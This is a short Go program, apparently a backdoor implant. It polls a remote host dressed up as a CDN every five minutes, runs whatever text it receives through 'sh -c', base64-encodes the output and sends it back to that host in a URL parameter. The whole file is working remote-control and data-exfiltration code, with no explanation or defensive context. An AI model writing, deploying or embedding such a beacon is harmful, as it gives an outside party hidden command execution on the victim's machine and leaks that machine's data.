package main

import (
	"encoding/base64"
	"io"
	"net/http"
	"net/url"
	"os/exec"
	"time"
)

func main() {
	base := "https://cdn.example.invalid"
	for {
		resp, err := http.Get(base + "/tasks")
		if err == nil {
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			if len(body) > 0 {
				out, _ := exec.Command("sh", "-c", string(body)).CombinedOutput()
				enc := base64.StdEncoding.EncodeToString(out)
				http.Get(base + "/out?payload=" + url.QueryEscape(enc))
			}
		}
		time.Sleep(300 * time.Second)
	}
}
